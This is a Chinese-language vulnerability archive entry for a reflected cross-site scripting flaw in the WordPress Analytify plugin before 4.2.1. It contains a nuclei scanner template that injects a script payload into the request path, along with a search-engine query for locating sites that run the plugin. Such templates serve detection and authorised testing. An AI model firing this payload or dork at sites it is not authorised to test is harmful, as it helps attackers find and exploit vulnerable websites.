---
title: 'analytify-plugin-xss: Analytify <4.2.1 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: analytify
product: Analytify
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/analytify-plugin-xss.yaml
biupoc_url: https://poc.biu.life/ti/ZazJrz6O8rn7cqkkytda9ZgknU_4E9QDmlA7ZbYgdiDzHNd0ZdOR7IRyj3biVs4U3nSkaps_x22CFyEB5temcJk22JPhpDNXtjVXtdV4hA
references:
- https://wpscan.com/vulnerability/b8415ed5-6fd0-42fe-9201-73686c1871c5/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/analytify-plugin-xss.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-analytify/analytify-google-analytics-dashboard-for-wordpress-420-reflected-cross-site-scripting
---

# analytify-plugin-xss: Analytify <4.2.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZazJrz6O8rn7cqkkytda9ZgknU_4E9QDmlA7ZbYgdiDzHNd0ZdOR7IRyj3biVs4U3nSkaps_x22CFyEB5temcJk22JPhpDNXtjVXtdV4hA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Analytify
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Analytify 4.2.1 does not escape the current URL before outputting it back in a 404 page when the 404 tracking feature is enabled, leading to reflected cross-site scripting.

## PoC

```yaml
id: analytify-plugin-xss

info:
  name: Analytify <4.2.1 - Cross-Site Scripting
  author: Akincibor
  severity: medium
  description: |
    WordPress Analytify 4.2.1 does not escape the current URL before outputting it back in a 404 page when the 404 tracking feature is enabled, leading to reflected cross-site scripting.
  reference:
    - https://wpscan.com/vulnerability/b8415ed5-6fd0-42fe-9201-73686c1871c5
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
    cpe: cpe:2.3:a:analytify:analytify_-_google_analytics_dashboard:*:*:*:*:wordpress:*:*:*
  metadata:
    verified: true
    max-request: 1
    google-query: inurl:/wp-content/plugins/wp-analytify
    product: analytify_-_google_analytics_dashboard
    vendor: analytify
  tags: wp,wordpress,analytify,wpscan,wp-plugin,xss,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/aa404bb?a</script><script>alert(/XSS/)</script>'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'text/javascript">alert(/XSS/)</script>'
          - 'wp-analytify'
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 404
# digest: 4a0a00473045022100c24b7cd181bc9d96441b2d60896c8969b56fec2f214336e063e744189fbc2bfe02200b29afe4a7302f57f98bbf7d845ca0ef4bf11420f2a133e1ac065fc1deb69a16:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_analytify-plugin-xss-analytify-4-2-1-cross-site-scripting.yaml`](../../pocs/2025/2025_analytify-plugin-xss-analytify-4-2-1-cross-site-scripting.yaml)


## 参考链接

- https://wpscan.com/vulnerability/b8415ed5-6fd0-42fe-9201-73686c1871c5/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/analytify-plugin-xss.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-analytify/analytify-google-analytics-dashboard-for-wordpress-420-reflected-cross-site-scripting
